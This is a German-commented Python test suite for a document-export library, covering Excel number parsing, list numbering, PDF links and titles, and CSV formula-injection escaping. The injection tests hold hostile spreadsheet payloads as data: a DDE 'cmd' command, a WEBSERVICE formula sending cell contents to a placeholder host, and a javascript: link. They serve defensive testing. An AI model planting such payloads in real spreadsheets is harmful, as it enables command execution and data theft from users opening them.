"""20.4.1: Excel, CSV, PDF und Word -- richtige Zahlen, keine Befehle, Listen und Titel."""

from __future__ import annotations

import csv
import io
import re
import zipfile

import pytest
from pypdf import PdfReader

from aquaticy import dateien, dokumente
from aquaticy.bloecke import als_klartext, zerlegen
from aquaticy.dateien import _csv_sicher, erstellen
from aquaticy.fetch import pdf_lesen
from aquaticy.office_schreiben import excel_aus, formel, word_aus
from aquaticy.pdf_schreiben import pdf_aus


def _zellen(text: str) -> dict[str, str]:
    """Was in den Zellen steht: "2.5" als Zahl, "'2.5" als Text, "=SUM(A1:A2)" als Formel."""
    blatt = zipfile.ZipFile(io.BytesIO(excel_aus(text))).read("xl/worksheets/sheet1.xml").decode()
    fertig = {}
    for ort, innen in re.findall(r'<c r="(\w+)"[^>]*>(.*?)</c>', blatt):
        if treffer := re.match(r"<f>(.*?)</f>(?:<v>(.*?)</v>)?", innen):
            fertig[ort] = f"={treffer[1]} -> {treffer[2]}"
        elif treffer := re.match(r"<v>(.*?)</v>", innen):
            fertig[ort] = treffer[1]
        else:
            fertig[ort] = "'" + re.sub(r"<[^>]+>", "", innen)
    return fertig


# -- Zahlen ---------------------------------------------------------------------------------------

def test_a_leading_zero_is_never_a_thousand() -> None:
    """Vorher stand statt 0,125 in der Excel-Datei 125."""
    zellen = _zellen("Name;Anteil\nA;0.125\nB;0.250\nC;1.250")
    assert [float(zellen[f"B{n}"]) for n in (2, 3, 4)] == [0.125, 0.25, 1.25]
    assert float(_zellen("Name;Anteil\nA;0,125\nB;1.250")["B3"]) == 1250, "deutsch bleibt deutsch"


def test_numbers_from_json_are_exact() -> None:
    zellen = _zellen('[{"Kurs": 1.234, "Menge": 1250, "klein": 0.00001}, {"Kurs": -2.5}]')
    assert [float(zellen[o]) for o in ("A2", "B2", "C2", "A3")] == [1.234, 1250, 0.00001, -2.5]
    umweg = dateien.erstellen("a.xlsx", "| Kurs |\n|---|\n| 1,234 |").daten
    assert "1,234" in dokumente.oeffnen("a.xlsx", umweg).text


@pytest.mark.parametrize(("text", "ort", "wert"), [
    ('Item,Price\nA,$5.00\nB,"$1,234"', "B3", 1234), ("a,b\nx,52.524\ny,52.52437", "B2", 52.524),
    ('a,b\nx,"1,234,567"\ny,2.5', "B2", 1234567), ("a;b\nx;1.234.567\ny;2,5", "B2", 1234567),
    ("a;b\nx;1.250\ny;Text", "B2", 1250), ("a;b\nx;12,5\ny;1.250", "B3", 1250)])
def test_the_table_tells_how_to_read_a_number(text: str, ort: str, wert: float) -> None:
    assert float(_zellen(text)[ort]) == wert


def test_without_a_head_the_first_row_counts() -> None:
    """Vorher galt die erste Zahl als Ueberschrift: 10 + 20 ergab 20."""
    assert _zellen("10\n20\n=SUMME(A1:A2)")["A3"] == "=SUM(A1:A2) -> 30"
    assert _zellen("Miete;650\nStrom;80\nSumme;=SUMME(B1:B2)")["B3"] == "=SUM(B1:B2) -> 730"
    assert _zellen("Milch;1,19\nBrot;3,49")["B1"] == "1.19"
    assert _zellen("[1.5, 2]") == {"A1": "1.5", "A2": "2"}
    for kopf in ("Name;2025;2026\nA;10;20\nS;=SUMME(B1:B2);", "Name;1;2\nAda;5;6"):
        assert _zellen(kopf)["B1"].startswith("'"), "Jahre und Nummern bleiben eine Kopfzeile"
    markdown = "| Miete | 650 |\n|---|---|\n| Strom | 80 |"
    assert _zellen(markdown)["B1"] == "'650", "Markdown hat eine"


def test_text_in_a_formula_stays() -> None:
    assert formel('=WENN(A1>1,5;"1,5 kg; klein";"2,5 kg")') == \
        'IF(A1>1.5,"1,5 kg; klein","2,5 kg")'
    assert formel('=IF(A1>1,"a;b","c")') == 'IF(A1>1,"a;b","c")'


# -- Befehle in CSV -------------------------------------------------------------------------------

DDE = "=cmd|' /C calc'!A0"


@pytest.mark.parametrize(("text", "sicher"), [
    # Ein Anfuehrungszeichen irgendwo in der Zeile schaltete den Schutz vorher ab.
    (f'x;{DDE};"a"', f'x;\'{DDE};"a"'), (f'5" Rohr;{DDE};6" Rohr', f'5" Rohr;\'{DDE};6" Rohr'),
    ('A;=WEBSERVICE("http://b.example/?x="&A1)', "A;'=WEBSERVICE(\"http://b.example/?x=\"&A1)"),
    ('A,=HYPERLINK("http://b.example")', "A,'=HYPERLINK(\"http://b.example\")"),
    # Excel trennt je nach Land mit Semikolon oder Komma -- auch in Anfuehrungszeichen.
    (f'1,"Schraube;{DDE}"', f'1,"Schraube;\'{DDE}"'), (f"a;b,{DDE}", f"a;b,'{DDE}"),
    ('a;"=IF(A1,""=cmd|x!A1"",2)"', 'a;"\'=IF(A1,""\'=cmd|x!A1"",2)"'),
    ('"=cmd|x"y;b', '"\'=cmd|x"y;b'),
    # Und was bleiben soll, bleibt.
    ("A;=ROUND(B2*1.19,2)", "A;=ROUND(B2*1.19,2)"), ('A,"=SUM(B2,C2)"', 'A,"=SUM(B2,C2)"'),
    ("x;-5;+1,5;- Punkt", "x;-5;+1,5;- Punkt"),
    ('1,"Danke, @anna; - ja"', '1,"Danke, @anna; - ja"'),
    ('"Er sagte ""=1"" laut";2', '"Er sagte ""=1"" laut";2')])
def test_no_cell_becomes_a_command(text: str, sicher: str) -> None:
    neu = erstellen("a.csv", f"Kopf\n{text}\n").daten.decode("utf-8-sig")
    assert neu == f"Kopf\n{sicher}\n"


def test_every_separator_is_checked() -> None:
    """Womit das Programm trennt, weiss Aquaticy nicht: Keine Lesart darf einen Befehl ergeben."""
    text = (f'a,"b;{DDE}",c\n"d\n{DDE}";e\n 5" x,{DDE}\n"";{DDE}\n;;"x"{DDE}\n'
            f'@SUM(1)*{DDE[1:]};"q"')
    neu = _csv_sicher(text)
    for trenner in ";,":
        for reihe in csv.reader(io.StringIO(neu), delimiter=trenner):
            assert not any(re.match(r"\s*[=+@-].*\|", zelle) for zelle in reihe), reihe


# -- Listen, Verweise, Titel ----------------------------------------------------------------------

def test_months_can_be_a_list_and_a_date_is_none() -> None:
    arten = [b.art for b in zerlegen("- Januar: 5 Grad\n- Februar: 6 Grad\n* Mai")]
    assert arten == ["punkt"] * 3
    assert [b.art for b in zerlegen("3. Mai 2027\n28. Dezember 2026")] == ["absatz"]


def test_a_list_counts_on() -> None:
    """Modelle schreiben gern "1. 1. 1." -- der Chat zaehlt weiter, die PDF tat es nicht."""
    def marken(text: str) -> list[str]:
        return [b.marke for b in zerlegen(text) if b.art == "punkt"]
    assert marken("1. a\n1. b\n   1. c\n   1. d\n1. e") == ["1.", "2.", "1.", "2.", "3."]
    assert marken("1. a\n2. b\n7. c\n8. d") == ["1.", "2.", "7.", "8."], "Spruenge bleiben"
    assert marken("1. a\n\nText\n\n1. b") == ["1.", "1."], "ein Absatz beginnt eine neue"
    assert "3. e" in als_klartext("1. a\n1. b\n1. e")
    nummern = zipfile.ZipFile(io.BytesIO(word_aus("1. a\n2. b\n7. c"))).read(
        "word/numbering.xml").decode()
    assert 'w:val="7"' in nummern, "auch Word springt mit"


def test_links_inside_the_document_are_only_text() -> None:
    text = "[Einleitung](#einleitung), [Plan](plan.pdf), [Ruf an](tel:+49421123) und `f[0](1)`"
    daten, _ = pdf_aus(text)
    assert "Einleitung, Plan, Ruf an und f[0](1)" in pdf_lesen(daten).text
    ziele = [a.get_object()["/A"]["/URI"] for a in PdfReader(io.BytesIO(daten)).pages[0]["/Annots"]]
    assert ziele == ["tel:+49421123"]
    assert als_klartext("[böse](javascript:alert(1))").strip() == "[böse](javascript:alert(1))"


def test_a_document_is_named_like_its_file() -> None:
    """Das PDF-Programm zeigt diesen Titel im Fenster. Vorher stand dort immer "Dokument"."""
    def titel(daten: bytes) -> str:
        return str(PdfReader(io.BytesIO(daten)).metadata.title)  # type: ignore[union-attr]
    assert titel(erstellen("Einkaufsliste.pdf", "Milch und Eier").daten) == "Einkaufsliste"
    assert titel(erstellen("a.pdf", "# Mietvertrag\n\nText").daten) == "Mietvertrag"
    assert titel(pdf_aus("Milk", sprache="en")[0]) == "Document"
    kern = zipfile.ZipFile(io.BytesIO(erstellen("Brief.docx", "Hallo").daten)).read(
        "docProps/core.xml").decode()
    assert "<dc:title>Brief</dc:title>" in kern
